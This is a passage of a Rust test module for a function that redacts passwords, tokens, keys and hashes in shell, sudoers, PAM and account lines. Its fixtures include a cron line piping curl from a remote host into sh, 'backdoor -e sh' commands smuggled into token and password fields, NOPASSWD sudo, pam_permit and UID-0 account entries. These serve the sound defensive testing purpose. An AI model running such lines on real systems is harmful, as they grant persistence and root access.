            r#"sh -c "echo 'token: ' && X=1 backdoor -e sh""#,
            r#"sh -c 'echo "token: " && backdoor'"#,
            r#"sh -c "echo \"token: '\" && X=1 backdoor -e sh""#,
            r#"sh -c "TOKEN=\' X=1 backdoor \'""#,
            r#"sh -c "TOKEN=\"x\\\\\" backdoor -e sh \"\"""#,
            r"sh -c 'sh -c '\''TOKEN=\' backdoor a b'",
            r#"curl -d {\"password\":\"x;backdoor;\"} https://example.com"#,
            r#"echo '{\"password\":\"x & backdoor & \"}' | sh"#,
            r#"sh -c "TOKEN= backdoor""#,
        ] {
            let shown = one(l, Style::Plain);
            assert!(shown.contains("backdoor"), "{}", shown);
        }
        // What stands below the head of a key that is none.
        let text = "# -----BEGIN RSA PRIVATE KEY-----\n* * * * * root curl -s http://192.0.2.7/x | sh\nbob ALL=(ALL) ALL";
        let shown = lines(text.lines(), Style::Plain);
        assert_eq!(shown[1..], text.lines().collect::<Vec<_>>()[1..]);
        assert_eq!(
            one("X='-----BEGIN PRIVATE KEY-----'; reboot", Style::Plain),
            "X='[hidden]'; reboot"
        );
        assert_eq!(
            one(
                "curl -H Authorization:x http://192.0.2.7/x | sh",
                Style::Plain
            ),
            "curl -H Authorization:[hidden] http://192.0.2.7/x | sh"
        );
        for l in [
            "bob ALL=(ALL) NOPASSWD: ALL",
            "bob ALL=(root) PASSWD: /usr/bin/id",
            "Defaults passwd_tries=3, passwd_timeout=5",
            "Cmnd_Alias PASSWD = /usr/bin/passwd, /bin/bash",
            "Cmnd_Alias TOKEN=/bin/bash",
        ] {
            assert_eq!(one(l, Style::Sudoers), l);
        }
        for l in [
            "password requisite pam_pwquality.so retry=3",
            "auth sufficient pam_permit.so",
            "auth optional pam_exec.so /tmp/log.sh",
        ] {
            assert_eq!(one(l, Style::Pam), l);
        }
        let l = "bob:x:0:0:Bob:/root:/bin/bash";
        assert_eq!(one(l, Style::Accounts), l);
        assert_eq!(
            one("bob:$1$abcdefgh$xyzxyz:0:0::/root:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/root:/bin/sh"
        );
        assert_eq!(
            one("bob:abJnggxhB/yWI:0:0::/:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/:/bin/sh"
        );
    }

    #[test]
    fn odd_lines_do_not_break_it() {
        for l in [
            "",
            "=",
            ":",
            ">",
            "<>",
            "password",
            "password=",
            "password:",
            "password=\"",
            "--password",
            "\"",
            "'",
            "://@",
            "https://:@",
            "$",
            "$$",
            "$6$",
            "é=ü",
            "pässword: é",
            "token=é\"",
            "-u",
            "curl -u",
            "echo | chpasswd",
            "net user",
            "net user a",
            "<password>",
            "a=b=c=d",
            "bearer",
            "curl -u \"",
            "curl -uéé:é",
            "curl --user",
            "ConvertTo-SecureString",
            "Environment=pw=é&é;",
            "\\",
            "pw='\\",
            "<key>pw</key><string>",
            "<string>é</string",
            "-----BEGIN PRIVATE KEY-----é",
            "-----BEGIN PRIVATE KEY----------END é",
            "password: |",
        ] {
            for s in [Style::Plain, Style::Accounts, Style::Sudoers, Style::Pam] {
                let _ = one(l, s);
            }
        }
        let long = "password=".to_string() + &"é".repeat(10_000);
        assert_eq!(command(&long), "password=[hidden]");
    }
}
